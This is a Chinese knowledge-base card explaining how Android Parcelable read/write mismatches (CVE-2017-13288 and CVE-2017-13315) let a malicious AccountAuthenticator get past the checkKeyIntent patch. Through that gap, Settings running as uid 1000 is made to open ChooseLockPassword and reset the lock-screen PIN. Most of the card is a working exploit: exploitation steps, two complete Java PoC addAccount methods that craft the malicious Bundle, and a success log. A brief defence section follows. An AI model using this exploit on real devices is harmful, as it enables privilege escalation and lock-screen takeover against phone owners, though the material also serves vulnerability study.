---
id: mobile-android-bundle-desync-bypass-checkkeyintent-settings-choose-lock-password
title: 利用 Parcelable 不匹配在 Bundle 第二次反序列化中“变出” KEY_INTENT：绕过 AccountManager 的 checkKeyIntent 补丁，以 Settings（uid 1000）启动隐藏 Activity 重设锁屏 PIN
type: scenario
domain: mobile
path: mobile/android
technique: bundle-double-deserialization-mismatch-checkkeyintent-bypass
tags:
- android
- parcelable
- bundle
- intent
- accountmanager
- settings
- privilege-escalation
- bundle-desync
- cve-2017-13288
- cve-2017-13315
cve:
- CVE-2017-13288
- CVE-2017-13315
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:22:19+08:00'
  notes: 已对照原文及图02/03/04/05 核对：checkKeyIntent 补丁逻辑、两次跨进程序列化流程、CVE-2017-13288 与 CVE-2017-13315 两段手工构造 Bundle 的 PoC 代码逐行一致、START ChooseLockPassword from uid 1000 日志与重设 PIN 界面一致、需用户点击 Authenticator 才触发 addAccount 的说明与原文一致；domain=mobile 与 path 首段一致；affected_versions 原文未明确给出，留空；作者名未入卡。
url: /docs/mobile/android/mobile-android-bundle-desync-bypass-checkkeyintent-settings-choose-lock-password/
draft: false
kb_aliases:
- 绕过 LaunchAnyWhere 补丁
- checkKeyIntent 绕过
- Bundle 风水
- KEY_INTENT 隐藏
- PeriodicAdvertisingReport 不匹配利用
- DcParamObject 不匹配利用
- Settings 任意 Activity 启动
- 重设锁屏 PIN
---

## 一句话结论

普通 App 注册为 AccountAuthenticator，在 `addAccount` 返回的 Bundle 里使用“第一次读写对齐、第二次错位”的不匹配 Parcelable 布局：Bundle 到达 system_server 的 AccountManagerService 时顶层没有 `KEY_INTENT`（躲过 `checkKeyIntent` 的签名校验），而 system_server 重新序列化后，`writeLong`/`readInt` 的 4 字节错位让 Settings 在第二次反序列化时把藏在 ByteArray 里的恶意 Intent 解析成一个新的 `KEY_INTENT` 键值对；Settings 随之以 uid 1000 调用 `startActivity(intent)`，可启动任意隐藏 Activity——例如 `ChooseLockPassword`，在不知道原锁屏口令的情况下重设锁屏 PIN（CVE-2017-13288、CVE-2017-13315）。

## 原理

- **背景（LaunchAnyWhere 与补丁）**：AccountManagerService 把 Authenticator 返回的 Bundle 中的 `AccountManager.KEY_INTENT` 交给 Settings 的 AddAccountSettings，后者 `bundle.getParcelable(KEY_INTENT)` 后直接 `startActivity(intent)`，普通 App 因此可借 Settings 的 system（uid 1000）身份启动任意 Activity。补丁 `checkKeyIntent(authUid, intent)` 用 `pm.resolveActivityAsUser` 取目标 ActivityInfo，若目标不是导出的系统 Activity 且 `pm.checkSignatures(authUid, targetUid) != SIGNATURE_MATCH` 就抛 `SecurityException`。
- **一次 Bundle 的两次跨进程序列化**：AppB 序列化1 → system_server 反序列化1（`getParcelable` 触发）→ `checkKeyIntent` 检查 → `writeBundle` 序列化2 → Settings 反序列化2 → `getParcelable(KEY_INTENT)` 并 `startActivity`。
- **绕过思路**：让第一轮 App 写出的字节与 system_server 的 `readFromParcel` 严格对齐，恶意 Intent 只是某个对象成员（如 ByteArray）里的数据而不是顶层 `KEY_INTENT`，检查自然通过；system_server 重新 `writeToParcel` 时按 write 端类型（long）写出，多出 4 字节；Settings 按 read 端类型（int）读入时发生错位——ByteArray 的长度被读成第一轮写入的 flag（=1），只吃掉 1 个 4 字节对齐块，紧接着的“KEY_INTENT”字符串会被当作新 key、`VAL_PARCELABLE(4)` + `android.content.Intent` 当作 value，恶意 `KEY_INTENT` 作为新键值对浮现。
- **案例 CVE-2017-13288（PeriodicAdvertisingReport，writeLong(txPower) vs readInt）**：Bundle 包两个键值对。第一个键值对是 `PeriodicAdvertisingReport`，恶意 `KEY_INTENT` 内容放在其 `mData` ByteArray 里；第一轮按 int 写 `syncHandle=1、txPower=1、rssi=1、dataStatus=1、flag=1、length`，随后直接放恶意 Intent 的原始字节。system_server 第一轮读错位吸收后通过检查并重新序列化：`writeLong(txPower)` 变成 8 字节（1, 0）。Settings 读到 `txPower=1、rssi=0`（错位）、`dataStatus=1、flag=1`，ByteArray 长度读成 1，只把 length 字段的首个 4 字节对齐块当成 mData，余下的恶意 Intent 字节被解析成第二个键值对 `KEY_INTENT`。
- **案例 CVE-2017-13315（DcParamObject，仅 writeLong(mSubId) vs readInt）**：没有可借用的 ByteArray 成员，改为三个键值对。第一对 `DcParamObject`（key “mismatch”、VAL_PARCELABLE、类名、mSubId 按 int 写 1）；第二对的 key 是 1 字符控制字符串（0x06），value 类型 `VAL_BYTEARRAY(13)`，内容即恶意 `KEY_INTENT` 字节；第三对 padding。第二轮 `mSubId` 写成 8 字节（1, 0），Settings 读 `mSubId=1` 后把多出的 4 字节 0 与紧随的字符串长度 1 当成空键，6 被当成类型（long），13 与 ByteArray 长度域的 8 字节被当成该 long 的值，恶意 `KEY_INTENT` 显现为第三个键值对。
- **触发交互**：Settings 已不再自动调用 addAccount，需要用户在 Settings → Users & accounts 中点击注册的 Authenticator，点击后才走 `addAccount` 链路（原文说明）。成功后日志可见 `START ... cmp=com.android.settings/.password.ChooseLockPassword (has extras) from uid 1000`，出现重设 PIN 界面，无需原 PIN 即可重设锁屏密码。
- **边界**：依赖设备存在上述不匹配 Parcelable（未打对应 2018.04/2018.05 安全补丁的 Android 系统）；需要用户点击一次 Authenticator；每个不匹配类的 Bundle 布局都要重新精确布置。

## 触发条件

- 设备系统含 `PeriodicAdvertisingReport` 或 `DcParamObject` 等不匹配 Parcelable 类（未打对应补丁）。
- 攻击者 App 可注册导出的 AccountAuthenticatorService（带 `android.accounts.AccountAuthenticator` intent-filter 与 meta-data）。
- 用户在 Settings → Users & accounts 中点击该 authenticator，触发 `addAccount()`。

## 利用步骤

1. Manifest 注册导出的 `AuthenticatorService`，intent-filter 为 `android.accounts.AccountAuthenticator`，meta-data 指向 `@xml/authenticator`。
2. `AuthenticatorService.onBind` 返回自定义 `AbstractAccountAuthenticator` 的 `getIBinder()`。
3. 在其 `addAccount` 中手工构造恶意 Bundle：用 Parcel 依次写 ArrayMap 原始字节（数量、key、`VAL_PARCELABLE(4)`、类名字符串、字段、恶意 Intent 字节…），在头部补写长度与魔数 `0x4C444E42`，`appendFrom` 后 `setDataPosition(0)` 再 `evilBundle.readFromParcel(bndlData)`，返回该 Bundle。
4. 用户点击 Authenticator 触发 `addAccount` → system_server 反序列化并通过 `checkKeyIntent` → `writeBundle` 重新序列化 → Settings 反序列化时 `KEY_INTENT` 浮现 → `startActivity(intent)`。
5. 目标 Activity 选 `com.android.settings/.password.ChooseLockPassword`，即可在不知道原锁屏口令的情况下重设 PIN。

## PoC

CVE-2017-13288 的 `addAccount`（原文，注释保留；`VAL_PACELABLE` 为原文拼写）：

```java
@Override
public Bundle addAccount(AccountAuthenticatorResponse response, String accountType, String authTokenType, String[] requiredFeatures, Bundle options) throws NetworkErrorException {
    Log.v(TAG, "addAccount");

    Bundle evilBundle = new Bundle();
    Parcel bndlData = Parcel.obtain();
    Parcel pcelData = Parcel.obtain();

    // Manipulate the raw data of bundle Parcel
    // Now we replace this right Parcel data to evil Parcel data
    pcelData.writeInt(2); // number of elements in ArrayMap
    /*****************************************/
    // mismatched object
    pcelData.writeString("mismatch");
    pcelData.writeInt(4); // VAL_PACELABLE
    pcelData.writeString("android.bluetooth.le.PeriodicAdvertisingReport"); // name of Class Loader
    pcelData.writeInt(1);//syncHandle
    pcelData.writeInt(1);//txPower
    pcelData.writeInt(1);//rssi
    pcelData.writeInt(1);//dataStatus
    pcelData.writeInt(1);// flag for data
    pcelData.writeInt(0x144); //length of KEY_INTENT:evilIntent
    // Evil object hide in PeriodicAdvertisingReport.mData
    pcelData.writeString(AccountManager.KEY_INTENT);
    pcelData.writeInt(4);
    pcelData.writeString("android.content.Intent");// name of Class Loader
    pcelData.writeString(Intent.ACTION_RUN); // Intent Action
    Uri.writeToParcel(pcelData, null); // Uri is null
    pcelData.writeString(null); // mType is null
    pcelData.writeInt(0x10000000); // Flags
    pcelData.writeString(null); // mPackage is null
    pcelData.writeString("com.android.settings");
    pcelData.writeString("com.android.settings.password.ChooseLockPassword");
    pcelData.writeInt(0); //mSourceBounds = null
    pcelData.writeInt(0); // mCategories = null
    pcelData.writeInt(0); // mSelector = null
    pcelData.writeInt(0); // mClipData = null
    pcelData.writeInt(-2); // mContentUserHint
    pcelData.writeBundle(null);
    ///////////////////////////////////////
    pcelData.writeString("Padding-Key");
    pcelData.writeInt(0); // VAL_STRING
    pcelData.writeString("Padding-Value"); //
    int length  = pcelData.dataSize();
    Log.d(TAG, "length is " + Integer.toHexString(length));
    bndlData.writeInt(length);
    bndlData.writeInt(0x4c444E42);
    bndlData.appendFrom(pcelData, 0, length);
    bndlData.setDataPosition(0);
    evilBundle.readFromParcel(bndlData);
    Log.d(TAG, evilBundle.toString());
    return evilBundle;
}
```

CVE-2017-13315 的构造（原文）：

```java
Bundle evilBundle = new Bundle();
Parcel bndlData = Parcel.obtain();
Parcel pcelData = Parcel.obtain();

// Manipulate the raw data of bundle Parcel
// Now we replace this right Parcel data to evil Parcel data
pcelData.writeInt(3); // number of elements in ArrayMap
/*****************************************/
// mismatched object
pcelData.writeString("mismatch");
pcelData.writeInt(4); // VAL_PACELABLE
pcelData.writeString("com.android.internal.telephony.DcParamObject"); // name of Class Loader
pcelData.writeInt(1);//mSubId

pcelData.writeInt(1);
pcelData.writeInt(6);
pcelData.writeInt(13);
//pcelData.writeInt(0x144); //length of KEY_INTENT:evilIntent
pcelData.writeInt(-1); // dummy, will hold the length
int keyIntentStartPos = pcelData.dataPosition();
// Evil object hide in ByteArray
pcelData.writeString(AccountManager.KEY_INTENT);
pcelData.writeInt(4);
pcelData.writeString("android.content.Intent");// name of Class Loader
pcelData.writeString(Intent.ACTION_RUN); // Intent Action
Uri.writeToParcel(pcelData, null); // Uri is null
pcelData.writeString(null); // mType is null
pcelData.writeInt(0x10000000); // Flags
pcelData.writeString(null); // mPackage is null
pcelData.writeString("com.android.settings");
pcelData.writeString("com.android.settings.password.ChooseLockPassword");
pcelData.writeInt(0); //mSourceBounds = null
pcelData.writeInt(0); // mCategories = null
pcelData.writeInt(0); // mSelector = null
pcelData.writeInt(0); // mClipData = null
pcelData.writeInt(-2); // mContentUserHint
pcelData.writeBundle(null);

int keyIntentEndPos = pcelData.dataPosition();
int lengthOfKeyIntent = keyIntentEndPos - keyIntentStartPos;
pcelData.setDataPosition(keyIntentStartPos - 4);  // backpatch length of KEY_INTENT
pcelData.writeInt(lengthOfKeyIntent);
pcelData.setDataPosition(keyIntentEndPos);
Log.d(TAG, "Length of KEY_INTENT is " + Integer.toHexString(lengthOfKeyIntent));

///////////////////////////////////////
pcelData.writeString("Padding-Key");
pcelData.writeInt(0); // VAL_STRING
pcelData.writeString("Padding-Value"); //

int length  = pcelData.dataSize();
Log.d(TAG, "length is " + Integer.toHexString(length));
bndlData.writeInt(length);
bndlData.writeInt(0x4c444E42);
bndlData.appendFrom(pcelData, 0, length);
bndlData.setDataPosition(0);
evilBundle.readFromParcel(bndlData);
Log.d(TAG, evilBundle.toString());
return evilBundle;
```

原文两案的真实调用日志（uid 1000 的 Settings 启动隐藏 Activity）：

```
05-07 06:24:34.337  4646  5693 I ActivityManager: START u0 {act=android.intent.action.RUN flg=0x10000000 cmp=com.android.settings/.password.ChooseLockPassword (has extras)} from uid 1000
```

## 变体与关联

- 一般的漏洞模式、Bundle 二进制格式与 7 个同类 CVE 表：[[mobile-android-parcelable-read-write-mismatch-bundle-shift]]。
- 背景是 LaunchAnyWhere 漏洞（AccountManager `KEY_INTENT` 任意 Activity 启动）及其 `checkKeyIntent` 补丁；两案分别是“借 ByteArray 成员藏 Intent”和“构造空键长值对”两种布局工艺。
- Android 其它借 Intent 越权/重定向手法：[[mobile-android-intent-redirection-fileprovider-grant-uri-private-file-read]]。

## 检测与防御

- 及时升级系统安全补丁（CVE-2017-13288/13315 等框架修复）。
- 限制 AccountAuthenticator 注册/导出；用户不要随意在 Settings 中添加未知账户类型。
- 系统侧对 `KEY_INTENT` 目标做更严格的校验与调用方/目标隔离，避免高权限 Settings 处理外部提供的 Intent。
- 检测日志中 `from uid 1000` 启动 ChooseLockPassword 等敏感 Activity 的异常调用；关注键为空/控制字符、长度异常的 Bundle 结构。
